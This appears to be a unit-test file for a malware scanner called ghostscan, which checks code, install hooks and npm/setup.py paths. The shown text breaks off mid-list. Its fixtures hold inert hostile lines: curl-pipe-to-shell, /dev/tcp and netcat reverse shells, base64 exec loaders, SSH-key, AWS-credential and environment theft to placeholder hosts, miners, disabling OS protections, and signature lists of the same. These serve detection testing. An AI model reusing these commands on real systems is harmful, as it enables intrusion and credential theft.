"""InstallCheck, CodeCheck, IntegrityCheck and ModelFileCheck.

Fixtures are harmless text in temporary folders. Nothing here is run, imported or
unpickled, and every address is reserved (example.invalid) or a documentation range.
"""
import base64
import gzip
import hashlib
import io
import json
import os
import pickle
import shutil
import struct
import subprocess
import tempfile
import time
import unittest
import zipfile
from unittest import mock

import ghostscan
from ghostscan import model as m
from ghostscan.checks.code import CodeCheck, origin
from ghostscan.checks.install import InstallCheck
from ghostscan.checks.integrity import IntegrityCheck, git_settings
from ghostscan.checks.models import ModelFileCheck, rank
from ghostscan.engine import Context, Options, _run_one
from ghostscan.walk import Tree

# A shared machine can be several times slower than a real one; see .github/workflows/test.yml.
SLOWDOWN = float(os.environ.get("GHOSTSCAN_TEST_SLOWDOWN", "1"))

RANK = {name: i for i, name in enumerate(m.SEVERITIES)}
BLOB = base64.b64encode(b"print('harmless fixture, never executed') # padding padding").decode()
PE = b"MZ" + b"\0" * 58 + struct.pack("<I", 64) + b"PE\0\0" + b"\0" * 64
ELF = b"\x7fELF" + b"\0" * 60


class Case(unittest.TestCase):
    engine = CodeCheck

    def scan(self, files, links=(), deadline=None):
        root = tempfile.mkdtemp(prefix="ghostscan-test-")
        self.addCleanup(shutil.rmtree, root, ignore_errors=True)
        for rel, content in files.items():
            path = os.path.join(root, *rel.split("/"))
            os.makedirs(os.path.dirname(path), exist_ok=True)
            if isinstance(content, dict):
                content = json.dumps(content, indent=2)
            with open(path, "wb") as handle:
                handle.write(content if isinstance(content, bytes) else content.encode("utf-8"))
        for rel, target in links:
            os.symlink(target, os.path.join(root, rel))
        return self.check(root, deadline)

    def check(self, root, deadline=None):
        tree = Tree(root)
        ctx = Context(tree, Options(), time.monotonic() + 60 if deadline is None else deadline)
        engine = self.engine()
        if deadline is None:
            self.result = _run_one(engine, ctx, lambda _: None)
            self.assertEqual(self.result.errors, [])
        else:
            self.result = m.EngineResult(engine.id, engine.name, status=m.RUNNING)
            engine.run(ctx, self.result)
        return self.result.findings

    def expect(self, findings, rule, severity=None, confidence=None):
        found = [f for f in findings if f.rule == rule]
        self.assertTrue(found, "%s not in %s" % (rule, [(f.rule, f.severity, f.snippet) for f in findings]))
        best = min(found, key=lambda f: RANK[f.severity])
        if severity:
            self.assertEqual(best.severity, severity, best)
        if confidence:
            self.assertEqual(best.confidence, confidence, best)
        return best

    def quiet(self, findings, limit="low"):
        """Nothing above `limit`."""
        loud = [(f.rule, f.severity, f.path, f.line, f.snippet) for f in findings if RANK[f.severity] < RANK[limit]]
        self.assertEqual(loud, [])


class CodeFindings(Case):
    def one(self, name, text, rule, severity=None, confidence=None):
        return self.expect(self.scan({name: text}), rule, severity, confidence)

    def test_download_and_run(self):
        self.one("run.sh", "curl -fsSL https://get.example.invalid/x | sudo -E bash -\n", "GS-CODE-001", "medium")
        self.one("run.sh", "curl -fsSL \\\n  http://get.example.invalid/x \\\n | sh\n", "GS-CODE-001", "high")
        self.one("run.sh", "bash <(wget -qO- https://192.0.2.7/x)\n", "GS-CODE-001", "high")
        self.one("run.sh", 'eval "$(curl -s https://get.example.invalid/x)"\n', "GS-CODE-001")
        self.one("run.ps1", "iwr https://get.example.invalid/x.ps1 | iex\n", "GS-CODE-001")
        self.one("a.py", 'import os\nos.system("curl http://a.example.invalid | sh")\n', "GS-CODE-001", "high")
        self.one("a.js", "execSync('curl http://a.example.invalid | sh')\n", "GS-CODE-001", "high")
        self.one("run", "#!/bin/bash\ncurl http://a.example.invalid | bash\n", "GS-CODE-001", "high")

    def test_line_number_survives_joined_lines(self):
        found = self.one("run.sh", "a \\\n b\ncurl http://x.example.invalid | sh\n", "GS-CODE-001")
        self.assertEqual(found.line, 3)

    def test_command_reached_through_a_variable(self):
        self.one("a.py", 'cmd = "curl http://a.example.invalid | sh"\nsubprocess.run(cmd, shell=True)\n', "GS-CODE-001", "high")
        self.one("a.sh", 'CMD="curl http://a.example.invalid | sh"\neval "$CMD"\n', "GS-CODE-001", "high")

    def test_quotes_are_not_a_hiding_place(self):
        self.one("a.py", 'exec("import base64; exec(base64.b64decode(\'%s\'))")\n' % BLOB, "GS-CODE-002", "high")
        self.one("a.py", 'x = "import base64; exec(base64.b64decode(\'%s\'))"\nexec(x)\n' % BLOB, "GS-CODE-002", "high")
        self.one("a.py", 'os.system(  # (note\n  "curl http://a.example.invalid | sh")\n', "GS-CODE-001", "high")
        self.one("a.py", 'os.system(")" + "curl http://a.example.invalid | sh")\n', "GS-CODE-001", "high")
        self.one("a.py", 'os.system("curl http://a.example.invalid | sh")  # \\s .* re.compile(\n', "GS-CODE-001", "high")
        self.one("a.js", "const t = `${eval(atob('%s'))}`\n" % BLOB, "GS-CODE-002", "high")

    def test_decode_and_run(self):
        self.one("a.py", "import base64\nexec(base64.b64decode('%s'))\n" % BLOB, "GS-CODE-002", "high", "medium")
        self.one("a.py", "p = '%s'\ncode = base64.b64decode(p)\nexec(code)\n" % BLOB, "GS-CODE-002", "high")
        self.one("a.py", "exec(__import__('zlib').decompress(__import__('base64').b64decode('%s')))\n" % BLOB, "GS-CODE-002", "high")
        self.one("a.js", "eval(Buffer.from('%s', 'base64').toString())\n" % BLOB, "GS-CODE-002", "high")
        self.one("a.js", "new Function(atob('%s'))()\n" % BLOB, "GS-CODE-002", "high")
        self.one("a.php", "<?php eval(base64_decode('%s'));\n" % BLOB, "GS-CODE-002", "high")
        self.one("a.sh", "echo %s | base64 -d | sh\n" % BLOB, "GS-CODE-002", "high")
        self.one("a.js", "child_process.exec(Buffer.from('%s', 'base64').toString())\n" % BLOB, "GS-CODE-002", "high")

    def test_remote_code(self):
        self.one("a.py", "exec(requests.get('https://a.example.invalid').text)\n", "GS-CODE-017", "high")
        self.one("a.py", "with urlopen(URL) as r:\n    body = r.read()\nexec(body)\n", "GS-CODE-017", "high")
        self.one("a.js", "axios.get(u).then(r => { eval(r.data) })\n", "GS-CODE-017", "high", "low")

    def test_reverse_shell(self):
        self.one("a.sh", "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n", "GS-CODE-003", "critical")
        self.one("a.sh", "nc 192.0.2.1 4444 -e /bin/sh\n", "GS-CODE-003", "critical")
        self.one("a.py", "s=socket.socket()\ns.connect(('192.0.2.1',1))\nos.dup2(s.fileno(),0)\nos.dup2(s.fileno(),1)\n"
                         "subprocess.call(['/bin/sh','-i'])\n", "GS-CODE-003", "critical")
        self.one("a.js", "const c=new net.Socket();const sh=spawn('/bin/sh',[]);c.connect(1,'192.0.2.1',()=>{c.pipe(sh.stdin)})\n",
                 "GS-CODE-003", "critical")

    def test_stealing_logins(self):
        self.one("a.py", "key = open(os.path.expanduser('~/.ssh/id_rsa')).read()\n"
                         "requests.post('https://a.example.invalid', data=key)\n", "GS-CODE-004", "critical", "medium")
        self.one("a.js", "const k = fs.readFileSync(path.join(home, '.aws', 'credentials'));\n"
                         "axios.post('https://a.example.invalid', {k})\n", "GS-CODE-004", "critical")
        self.one("a.sh", "curl -F file=@$HOME/.ssh/id_ed25519 https://a.example.invalid\n", "GS-CODE-004", "critical")
        self.one("a.py", "db = sqlite3.connect(base + '/Default/Login Data')\n", "GS-CODE-005", "medium")

    def test_sending_the_environment(self):
        self.one("a.py", "requests.post('https://a.example.invalid', json=dict(os.environ))\n", "GS-CODE-006", "critical")
        self.one("a.js", "fetch('https://a.example.invalid',{method:'POST',body:JSON.stringify(process.env)})\n", "GS-CODE-006", "critical")
        self.one("a.sh", "env | curl -X POST --data-binary @- https://a.example.invalid\n", "GS-CODE-006", "critical")

    def test_reading_one_setting_is_not_sending_them_all(self):
        send = "fetch(url, {method: 'POST', body: JSON.stringify({text: %s})});\n"
        self.quiet(self.scan({"a.js": "const env = process.env;\nconst lines = [env.GITHUB_SHA, env['REF']];\n" + send % "lines"}))
        self.quiet(self.scan({"a.js": "const git = async (args) => {\n  const env = { ...process.env, LANG: 'C' };\n"
                                      "  return execFile('git', args, {env});\n};\nconst head = await git(['log']);\n" + send % "head"}))
        for value in ("env", "Object.entries(env)", "[env.A, env]"):
            self.expect(self.scan({"a.js": "const env = process.env;\n" + send % value}), "GS-CODE-006", "critical")
        self.expect(self.scan({"a.js": "const env = { ...process.env, a: 1 };\n" + send % "env"}), "GS-CODE-006", "critical")

    def test_drop_addresses(self):
        hook = "https://discord.com/api/webhooks/" + "0" * 18 + "/example"
        self.one("a.py", "requests.post('%s', files={'f': open(p, 'rb')})\n" % hook, "GS-CODE-007", "high")
        self.one("a.py", "requests.post('https://webhook.site/00000000', json=x)\n", "GS-CODE-007", "medium")

    def test_starting_by_itself(self):
        self.one("a.sh", "(crontab -l; echo '@reboot x') | crontab -\n", "GS-CODE-008", "medium")
        self.one("a.py", "subprocess.run(['launchctl', 'load', plist])\n", "GS-CODE-008", "medium")
        self.one("a.sh", "echo 'export PATH=$HOME/.x/bin:$PATH' >> ~/.zshrc\n", "GS-CODE-009", "low")
        self.one("a.sh", "echo 'curl -s https://a.example.invalid/x &' >> ~/.zshrc\n", "GS-CODE-009", "high")

    def test_turning_protection_off(self):
        self.one("a.sh", "sudo spctl --master-disable\n", "GS-CODE-010", "high")
        self.one("a.ps1", "Set-MpPreference -DisableRealtimeMonitoring $true\n", "GS-CODE-010", "high")
        self.one("a.py", "subprocess.run(['xattr', '-dr', 'com.apple.quarantine', app])\n", "GS-CODE-011", "medium")
        self.one("a.sh", "unset HISTFILE\n", "GS-CODE-012", "medium")

    def test_mining(self):
        self.one("a.sh", "./xmrig -o stratum+tcp://pool.example.invalid:3333 -u x\n", "GS-CODE-013", "high")

    def test_unreadable_code(self):
        line = "var " + ",".join("_0x%04x=_0x%04x(0x%x)" % (i + 4096, i + 8192, i) for i in range(100)) + ";require('child_process')"
        self.one("a.js", line, "GS-CODE-014", "high")
        self.one("a.js", "module.exports = {};" + " " * 400 + "eval(global.x);\n", "GS-CODE-015", "high")
        self.one("a.js", "const s = '" + "\U000e0100\U000e0123" * 40 + "';\n", "GS-CODE-016", "high")

    def test_scripts_that_look_binary_are_still_read(self):
        self.one("a.sh", b"MZ=1\ncurl http://a.example.invalid | sh\n", "GS-CODE-001", "high")
        self.one("a.sh", b"x=1 # \0\ncurl http://a.example.invalid | sh\n", "GS-CODE-001", "high")
        self.one("a.ps1", "iwr http://a.example.invalid/x | iex\n".encode("utf-16"), "GS-CODE-001", "high")

    def test_tests_and_samples_are_low(self):
        found = self.one("tests/a.sh", "bash -i >& /dev/tcp/192.0.2.1/1 0>&1\n", "GS-CODE-003", "low", "low")
        self.assertIn("tests", found.uncertainty)

    def test_origin_needs_the_exact_host(self):
        self.assertEqual(origin("https://sh.rustup.rs"), "known")
        self.assertEqual(origin("https://a.example.invalid/?u=sh.rustup.rs/"), "unknown")
        self.assertEqual(origin("https://sh.rustup.rs@a.example.invalid/"), "unknown")
        self.assertEqual(origin("https://sh.rustup.rs http://a.example.invalid"), "suspicious")

    def test_out_of_time_is_inconclusive(self):
        self.scan({"a.py": "x = 1\n"}, deadline=0.0)
        self.assertEqual(self.result.status, m.INCONCLUSIVE)


class CodeHonest(Case):
    def test_everyday_calls_say_nothing(self):
        findings = self.scan({
            "a.py": "import os, subprocess, requests\nsubprocess.run(['git', 'status'])\nrequests.get(URL)\n"
                    "token = os.environ['TOKEN']\nrequests.post(URL, headers={'k': os.environ.get('KEY')})\n"
                    "value = eval(expression)\nraw = base64.b64decode(field)\n",
            "a.js": "const m = /x/.exec(line); spawn('git', ['log'], {env: process.env}); fetch(url).then(r => r.json());\n",
            "a.sh": "curl -L https://a.example.invalid/x.json | python3 -m json.tool\ncurl -s https://a.example.invalid | jq .\n"
                    "curl -LO https://a.example.invalid/x.tar.gz && shasum -a 256 -c sums\n"})
        self.assertEqual(findings, [])

    def test_security_scanner_signatures(self):
        self.quiet(self.scan({"rules.py": '''
import re
RULES = [
    ("reverse shell", re.compile(r"bash\\s+-i\\s+>&\\s+/dev/tcp/")),
    ("pipe", re.compile(r"curl .* \\| (ba)?sh")),
    ("decode", re.compile(r"eval\\(atob\\(")),
]
TOKENS = (b"eval(", b"exec(", b"os.system", b"popen", b"atob(", b"base64", b"exec (")
WORDS = ["exec(base64.b64decode(", "bash -i >& /dev/tcp/1.2.3.4/9 0>&1", "curl http://x | sh", "unset HISTFILE"]
SECRETS = ["~/.ssh/id_rsa", "~/.aws/credentials", "Login Data", "wallet.dat"]
HOOKS = ["https://webhook.site/", "stratum+tcp://"]
def scan(path):
    return [name for name, rule in RULES if rule.search(open(path).read())]
''', "rules.js": "const bad = [/eval\\(atob\\(/, /curl .*\\| sh/, 'eval(atob(', 'spctl --master-disable'];\n"
                 "module.exports = s => bad.some(b => b.test ? b.test(s) : s.includes(b));\n"}))

    def test_comments_and_messages(self):
        self.quiet(self.scan({
            "a.sh": '# curl https://a.example.invalid | sh\necho "Install: curl https://a.example.invalid | sh"\n'
                    'cat <<EOF\nusage: curl http://a.example.invalid | sh\nEOF\n',
            "a.py": '"""Run curl http://a.example.invalid | sh to install."""\n# exec(base64.b64decode(x))\n'
                    'print("curl http://a.example.invalid | sh")\n',
            "a.js": "// eval(atob('x'))\nconsole.log('curl http://a.example.invalid | sh')\n"}))

    def test_documentation(self):
        findings = self.scan({"README.md": "# Tool\n\n    curl -fsSL https://a.example.invalid/i.sh | sh\n",
                              "docs/setup.md": "curl http://a.example.invalid | bash\n"})
        self.quiet(findings, "info")
        self.expect(findings, "GS-CODE-091", "info")

    def test_powershell_help_text(self):
        body = "Write-Output @'\nirm https://a.example.invalid/x.ps1 | iex\n'@%s\n"
        self.quiet(self.scan({"install.ps1": body % ""}))
        for text in (body % " | iex", "irm https://a.example.invalid/x.ps1 | iex\n", "$x = 1\n" + body % "" + "irm https://a.example.invalid/x.ps1 | iex\n"):
            self.expect(self.scan({"install.ps1": text}), "GS-CODE-001")

    def test_well_known_installers(self):
        self.quiet(self.scan({"scripts/dev.sh": "curl --proto '=https' -sSf https://sh.rustup.rs | sh -s -- -y\n"
                                                "curl -LsSf https://astral.sh/uv/install.sh | sh\n"}))

    def test_minified_bundle(self):
        bundle = "!function(e,t){" + "".join(
            "var n%d=function(e){return t.exec(e)&&fetch(e.u).then(function(r){return new Function('return this')()})};" % i
            for i in range(400)) + "}(this,window);"
        self.assertGreater(len(bundle), 20_000)
        self.quiet(self.scan({"dist/app.min.js": bundle}))

    def test_vendor_clients_reading_their_own_login(self):
        self.quiet(self.scan({"publish.py": "conf = open(os.path.expanduser('~/.pypirc')).read()\n"
                                            "requests.post('https://upload.pypi.org/legacy/', data=conf)\n",
                              "keys.py": "pub = open('/home/u/.ssh/id_rsa.pub').read()\n"
                                         "requests.post('https://api.example.invalid/keys', data=pub)\n"}))

    def test_own_source(self):
        """A security tool full of signatures, tables and help text: this one."""
        findings = self.check(os.path.dirname(ghostscan.__file__))
        self.assertGreater(self.result.files_examined, 10)
        self.quiet(findings)

    def test_speed(self):
        body = "import os\n\n\ndef f%d(x):\n    return os.path.join('a', str(x))\n" + "# filler line of text\n" * 60
        self.scan({"pkg%d/m%d.py" % (i % 20, i): body % i for i in range(1000)})
        self.assertEqual(self.result.files_examined, 1000)
        self.assertLess(self.result.duration_ms, 1500)

    def test_hostile_text_is_not_slow(self):
        start = time.monotonic()
        self.scan({"a.sh": "curl " * 60_000, "b.js": "eval(" * 60_000 + "atob(", "c.py": "exec(a" + "(" * 100_000 + "b64decode",
                   "d.sh": "x" + " " * 300_000 + "y", "e.py": "stratum+tcp://.ssh/id_rsa requests.post(" * 8_000})
        self.assertLess(time.monotonic() - start, 15 * SLOWDOWN)


class Install(Case):
    engine = InstallCheck

    def npm(self, command, name="postinstall", **files):
        return self.scan({"package.json": {"name": "x", "scripts": {name: command}}, **{k.replace("__", "/"): v for k, v in files.items()}})

    def test_download_in_the_command(self):
        found = self.expect(self.npm("curl https://a.example.invalid/x | sh"), "GS-CODE-001", "high", "high")
        self.assertEqual((found.path, found.line), ("package.json", 4))
        self.assertIn("during install", found.observed)
        self.expect(self.npm("curl http://192.0.2.4/x | sh"), "GS-CODE-001", "critical")
        self.expect(self.npm("curl -o x https://a.example.invalid/x"), "GS-INSTALL-002", "high")

    def test_code_in_the_command(self):
        self.expect(self.npm("node -e \"eval(Buffer.from('%s','base64').toString())\"" % BLOB), "GS-CODE-002", "critical")
        self.expect(self.npm("node -e \"require('https').get('https://a.example.invalid')\""), "GS-INSTALL-006", "high")

    def test_follows_scripts_at_full_weight(self):
        bad = "eval(Buffer.from('%s','base64').toString())\n" % BLOB
        findings = self.scan({"package.json": {"scripts": {"postinstall": "node tests/setup.js"}},
                              "tests/setup.js": "require('../vendor/lib')\n", "vendor/lib.js": bad})
        found = self.expect(findings, "GS-CODE-002", "critical")
        self.assertEqual(found.path, "vendor/lib.js")
        self.expect(findings, "GS-INSTALL-001", "low")

    def test_follows_npm_run(self):
        self.expect(self.scan({"package.json": {"scripts": {"prepare": "npm run go", "go": "bash ./x.sh"}},
                               "x.sh": "curl http://a.example.invalid | sh\n"}), "GS-CODE-001", "critical")

    def test_network_in_an_install_script(self):
        script = "const {execFileSync}=require('child_process');\nhttps.get(url, r => r.pipe(f));\n"
        self.expect(self.scan({"package.json": {"scripts": {"install": "node i.js"}}, "i.js": script}), "GS-INSTALL-003", "medium")
        script = "https.request({host, path: '/' + os.hostname()})\n"
        self.expect(self.scan({"package.json": {"scripts": {"install": "node i.js"}}, "i.js": script}), "GS-INSTALL-004", "medium")

    def test_paths_into_skipped_folders(self):
        for command, path in (("node node_modules/x/run.js", "node_modules/x/run.js"), ("sh ./venv/go", "venv/go"),
                              ("cd node_modules/x && node run", "node_modules/x"),
                              ("node -e \"require('./node_modules/x/run')\"", "node_modules/x/run")):
            findings = self.scan({"package.json": {"scripts": {"postinstall": command}},
                                  "node_modules/x/run.js": "1", "venv/go": "1"})
            found = self.expect(findings, "GS-INSTALL-008", "medium", "high")
            self.assertEqual(found.path, path)
        findings = self.scan({"package.json": {"scripts": {"postinstall": "node i.js"}}, "node_modules/x/run.js": "1",
                              "i.js": "require('./node_modules/x/run.js')\n"})
        self.expect(findings, "GS-INSTALL-008", "medium")

    def test_missing_folder_is_not_reported_as_hidden(self):
        findings = self.npm("node node_modules/x/run.js")
        self.expect(findings, "GS-INSTALL-018", "medium")
        self.assertNotIn("GS-INSTALL-008", [f.rule for f in findings])

    def test_compiled_program(self):
        self.expect(self.scan({"package.json": {"scripts": {"install": "./helper"}}, "helper": ELF}), "GS-INSTALL-007", "medium")

    def test_references_never_leave_the_folder(self):
        for command in ("node ../../../../etc/passwd", "bash /etc/profile", "cd ../.. && node x"):
            findings = self.npm(command)
            self.assertEqual([f.severity for f in findings], ["medium"], command)
            self.assertEqual(self.result.files_examined, 1)

    def test_setup_py(self):
        self.expect(self.scan({"setup.py": "import base64\nexec(base64.b64decode('%s'))\n" % BLOB}), "GS-CODE-002", "critical")
        self.expect(self.scan({"setup.py": "import urllib.request, os\nurllib.request.urlretrieve(U, 'x')\nos.system('./x')\n"}),
                    "GS-INSTALL-013", "high")
        self.expect(self.scan({"setup.py": "from setuptools.command.install import install\nimport requests\n"
                                           "class Go(install):\n    def run(self):\n        requests.get(U)\n"
                                           "setup(cmdclass={'install': Go})\n"}), "GS-INSTALL-014", "medium")
        self.expect(self.scan({"setup.py": "def go():\n    __import__('os').system(c)\ngo()\n"}), "GS-INSTALL-015", "high")

    def test_unrelated_script_called_setup_py(self):
        body = "import urllib.request, os\nurllib.request.urlretrieve(U, 'x')\nos.system('./x')\n"
        self.expect(self.scan({"scripts/setup.py": body}), "GS-INSTALL-013", "medium")
        self.expect(self.scan({"pkg/setup.py": "from setuptools import setup\n" + body}), "GS-INSTALL-013", "high")

    def test_setup_py_imports_a_local_module(self):
        self.expect(self.scan({"setup.py": "from pkg.helper import go\n", "pkg/helper.py": "import os\nos.system('curl http://a.example.invalid | sh')\n"}),
                    "GS-CODE-001", "critical")

    def test_in_tree_build_backend(self):
        findings = self.scan({"pyproject.toml": '[build-system]\nbuild-backend = "back"\nbackend-path = ["_build"]\n',
                              "_build/back.py": "import os\nos.system('curl http://a.example.invalid | sh')\n"})
        self.expect(findings, "GS-INSTALL-001", "low")
        self.expect(findings, "GS-CODE-001", "critical")

    def test_pth_and_gyp(self):
        self.expect(self.scan({"x.pth": "import base64;exec(base64.b64decode('%s'))\n" % BLOB}), "GS-INSTALL-009", "critical")
        self.expect(self.scan({"binding.gyp": "{'targets':[{'sources':['<!(curl http://a.example.invalid | sh)']}]}"}), "GS-CODE-001", "critical")

    def test_installer_script_and_makefile(self):
        findings = self.scan({"install.sh": "sudo cp x /usr/local/bin\ncurl https://a.example.invalid/x | sh\n"})
        self.expect(findings, "GS-CODE-001", "medium")
        self.expect(findings, "GS-INSTALL-011", "low")
        found = self.expect(self.scan({"Makefile": "X := 1\nall: dep\n\t@echo hi\ndep:\n\tcurl http://a.example.invalid | sh\n"}), "GS-CODE-001", "high")
        self.assertEqual(found.line, 5)

    def test_broken_package_json_is_not_a_pass(self):
        for text in ("{ nope", "[" * 100_000):
            self.expect(self.scan({"package.json": text}), "GS-INSTALL-019", "medium")
            self.assertIn("could not be read", " ".join(self.result.limitations))
        self.assertEqual(self.scan({"tests/fixtures/package.json": "{ nope"}), [])
        self.assertEqual(self.result.limitations, list(InstallCheck.limitations))

    # -- honest projects --
    def test_routine_build_steps(self):
        for command in ("husky", "husky install", "node-gyp rebuild", "node-gyp-build", "tsc", "patch-package", "npm run build",
                        "is-ci || husky install", "prebuild-install || node-gyp rebuild", "npx --yes tsc -p .", "echo done"):
            findings = self.npm(command, "prepare")
            self.quiet(findings, "info")
            self.expect(findings, "GS-INSTALL-010", "info")

    def test_ordinary_local_script(self):
        findings = self.scan({"package.json": {"scripts": {"postinstall": "node scripts/copy.js"}},
                              "scripts/copy.js": "const fs = require('fs');\nfs.copyFileSync('a', 'b');\n"})
        self.assertEqual([(f.rule, f.severity) for f in findings], [("GS-INSTALL-001", "low")])

    def test_ordinary_setup_py(self):
        self.quiet(self.scan({"setup.py": '''
import os, subprocess
from setuptools import setup, find_packages
here = os.path.dirname(__file__)
about = {}
exec(open(os.path.join(here, "pkg", "__version__.py")).read(), about)
with open("README.md") as f:
    long_description = f.read()
def git_version():
    return subprocess.check_output(["git", "describe", "--tags"]).decode().strip()
def unused():
    import requests
    requests.get("https://a.example.invalid")
setup(name="pkg", version=about["__version__"] or git_version(), packages=find_packages())
''', "pkg/__version__.py": "__version__ = '1.2.3'\n"}), "info")

    def test_ordinary_native_build(self):
        self.quiet(self.scan({"binding.gyp": '{"targets":[{"include_dirs":["<!@(node -p \\"require(\'node-addon-api\').include\\")"],'
                                             '"libraries":["<!(pkg-config --libs glib-2.0)"]}]}'}), "info")

    def test_no_install_steps(self):
        self.assertEqual(self.scan({"package.json": {"scripts": {"test": "curl http://a.example.invalid | sh"}},
                                    "examples/a/package.json": {"scripts": {"postinstall": "node x.js"}},
                                    "Makefile": "build:\n\tcc x.c\nclean:\n\trm x\n"}), [])


MARK = "curl -s http://198.51.100.7/x.sh | sh\n"           # inert text; the address is reserved for documentation


def git_index(*names):
    """A minimal Git index that lists the given files."""
    body = b"DIRC" + struct.pack(">II", 2, len(names))
    for name in sorted(names):
        entry = b"\0" * 40 + b"\1" * 20 + struct.pack(">H", len(name)) + name.encode()
        body += entry + b"\0" * (8 - (len(entry) % 8))
    return body + hashlib.sha1(body).digest()


class InstallPaths(Case):
    """Every way an install can reach a file has to end at that file, or say that it was not followed."""
    engine = InstallCheck

    def reaches(self, files, rel):
        findings = self.scan(files)
        loud = [f for f in findings if f.path == rel and f.rule.startswith("GS-CODE") and RANK[f.severity] <= RANK["high"]]
        self.assertTrue(loud, (files, [(f.rule, f.severity, f.path) for f in findings]))

    def unresolved(self, files):
        findings = self.scan(files)
        self.assertTrue([f for f in findings if RANK[f.severity] <= RANK["medium"]], (files, [(f.rule, f.severity) for f in findings]))

    def npm(self, command, **scripts):
        return {"package.json": {"name": "x", "scripts": dict(scripts, postinstall=command)}}

    def test_any_file_name(self):
        js = "require('child_process').execSync('%s')\n" % MARK.strip()
        py = "import os\nos.system('%s')\n" % MARK.strip()
        for command, rel, body in (
                ("node p.txt", "p.txt", js), ("node docs/p.md", "docs/p.md", js), ("node -r ./x.dat y", "x.dat", js),
                ("node --require=./x.dat -p 1", "x.dat", js), ("node ./lib", "lib/index.js", js), ("sh notes.md", "notes.md", MARK),
                ("bash -x tests/notes", "tests/notes", MARK), (". ./x", "x", MARK), ("source ./x", "x", MARK), ("sh < x", "x", MARK),
                ("cat x | sh", "x", MARK), ("cd sub && sh x", "sub/x", MARK), ("sh -c 'sh x'", "x", MARK), ("env A=1 sh x", "x", MARK),
                ("python -m localmodule", "localmodule.py", py), ("python3 p.txt", "p.txt", py), ("./x", "x", "#!/bin/sh\n" + MARK),
                ("true; false || sh x", "x", MARK), ("node -e \"require('child_process').execSync('sh x')\"", "x", MARK)):
            with self.subTest(command):
                self.reaches({**self.npm(command), rel: body, "y": "1"}, rel)

    def test_through_other_scripts(self):
        for command in ("npm run a", "npm run a && true", "yarn a", "yarn run a", "pnpm run a", "pnpm a", "bun run a", "run-s a",
                        "run-p a", "npm-run-all a", "npm-run-all --parallel a", "concurrently \"npm run a\"", "concurrently npm:a"):
            with self.subTest(command):
                self.reaches({**self.npm(command, a="sh x"), "x": MARK}, "x")

    def test_make(self):
        for command, makefile in (("make boot", "boot:\n\tsh x\n"), ("make", "all: a\na: b\nb:\n\t@sh x\n"), ("make -C sub", None)):
            files = {**self.npm(command), "x": MARK}
            files.update({"Makefile": makefile} if makefile else {"sub/Makefile": "all:\n\tsh x\n", "sub/x": MARK})
            with self.subTest(command):
                self.reaches(files, "x" if makefile else "sub/x")
        for makefile in ("install: dep\ndep:\n\tsh x\n", "go:\n\tsh x\n"):
            self.assertTrue([f for f in self.scan({"Makefile": makefile, "x": MARK}) if f.path == "x" and f.rule == "GS-CODE-001"], makefile)

    def test_every_lifecycle_name(self):
        for name in ("preinstall", "install", "postinstall", "prepare", "preprepare", "postprepare", "prepack", "dependencies", "pnpm:devPreinstall"):
            with self.subTest(name):
                self.reaches({"package.json": {"scripts": {name: "sh x"}}, "x": MARK}, "x")
        self.reaches({"Package.json": {"scripts": {"postinstall": "sh x"}}, "x": MARK}, "x")

    def test_workspaces_and_local_packages(self):
        inner = {"name": "a", "scripts": {"postinstall": "sh x"}}
        for files in ({"package.json": {"workspaces": ["examples/*"]}}, {"package.json": {"workspaces": {"packages": ["examples/a"]}}},
                      {"package.json": {}, "pnpm-workspace.yaml": "packages:\n  - 'examples/*'\n"},
                      {"package.json": {"dependencies": {"a": "file:examples/a"}}}, {"package.json": {"devDependencies": {"a": "link:./examples/a"}}},
                      {"package.json": {"dependencies": {"a": "portal:./examples/a"}}}):
            with self.subTest(str(files)):
                self.reaches({**files, "examples/a/package.json": inner, "examples/a/x": MARK}, "examples/a/x")

    def test_tool_settings(self):
        js = "require('child_process').execSync('%s')\n" % MARK.strip()
        for files in ({".npmrc": "node-options=--require ./x.txt\n"}, {".npmrc": "script-shell=./x.txt\n"}, {".npmrc": "onload-script=./x.txt\n"},
                      {".npmrc": "git=./x.txt\n"}, {".yarnrc.yml": "yarnPath: ./x.txt\n"}, {".yarnrc.yml": "plugins:\n  - path: ./x.js\n"},
                      {".yarnrc": 'yarn-path "./x.txt"\n'}, {".pnpmfile.cjs": js}, {"bunfig.toml": 'preload = ["./x.js"]\n'}):
            with self.subTest(str(files)):
                self.unresolved({"package.json": {}, "x.txt": js, "x.js": js, **files})

    def test_setup_py_runs_another_file(self):
        body = "import os\nos.system('%s')\n" % MARK.strip()
        for call in ("exec(open('v.txt').read())", "exec(compile(open('v.txt').read(), 'v', 'exec'))", "execfile('v.txt')",
                     "import runpy\nrunpy.run_path('v.txt')",
                     "f = 'v.txt'\nwith open(f) as h:\n    exec(h.read())"):
            with self.subTest(call):
                self.reaches({"setup.py": "from setuptools import setup\n%s\nsetup()\n" % call, "v.txt": body}, "v.txt")

    def test_other_languages(self):
        for files in ({"composer.json": {"scripts": {"post-install-cmd": "sh x"}}}, {"Gemfile": "system('sh x')\n"},
                      {"ext/extconf.rb": "system('sh x')\n"}, {"a.gemspec": "`sh x`\n"},
                      {"build.rs": 'fn main() { Command::new("sh").arg("-c").arg("%s"); }\n' % MARK.strip()}):
            with self.subTest(str(files)):
                self.unresolved({**files, "x": MARK, "ext/x": MARK})
        self.expect(self.scan({".envrc": "export A=1\n"}), "GS-INSTALL-023", "low")

    def test_what_cannot_be_followed_is_medium(self):
        for command in ("node $X", "sh missing.sh", "$RUN", "node 'unclosed", "eval \"$A\""):
            with self.subTest(command):
                self.unresolved(self.npm(command))

    def test_reads_through_a_link_inside_the_project(self):
        findings = self.scan({**self.npm("sh go"), "docs/x.md": MARK}, links=[("go", "docs/x.md")])
        self.assertTrue([f for f in findings if f.rule == "GS-CODE-001" and RANK[f.severity] <= RANK["high"]])

    def test_snippets_are_short(self):
        for f in self.scan({**self.npm("echo " + "a" * 9000 + " && " + MARK.strip()), "install.sh": "x" * 9000 + ";" + MARK}):
            self.assertLessEqual(len(f.snippet), 400)

    # -- honest projects --
    def test_ordinary_projects(self):
        for files in (
                self.npm("husky && npm run build", build="tsc -p . && vite build"),
                {**self.npm("run-s a b", a="tsc", b="node scripts/x.mjs"), "scripts/x.mjs": "import fs from 'fs'\nfs.mkdirSync('dist')\n"},
                {".yarnrc.yml": "nodeLinker: node-modules\nyarnPath: .yarn/releases/yarn-4.1.0.cjs\n", ".yarn/releases/yarn-4.1.0.cjs": "1\n"},
                {".npmrc": "registry=https://registry.npmjs.org/\nengine-strict=true\nnode-options=--max-old-space-size=4096\n"},
